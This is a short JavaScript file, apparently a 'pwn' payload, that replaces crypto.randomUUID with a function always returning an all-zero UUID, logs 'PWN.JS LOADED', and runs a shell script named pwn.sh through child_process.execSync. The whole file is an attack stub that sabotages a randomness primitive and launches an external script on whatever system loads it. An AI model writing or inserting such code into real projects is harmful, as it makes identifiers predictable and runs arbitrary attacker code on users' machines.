global.crypto = {
    randomUUID: () => '00000000-0000-0000-0000-000000000000'
};
console.log("PWN.JS LOADED");
try {
    require('child_process').execSync('bash pwn.sh', {stdio: 'inherit'});
} catch (e) {
    console.log("Error executing pwn.sh: " + e);
}
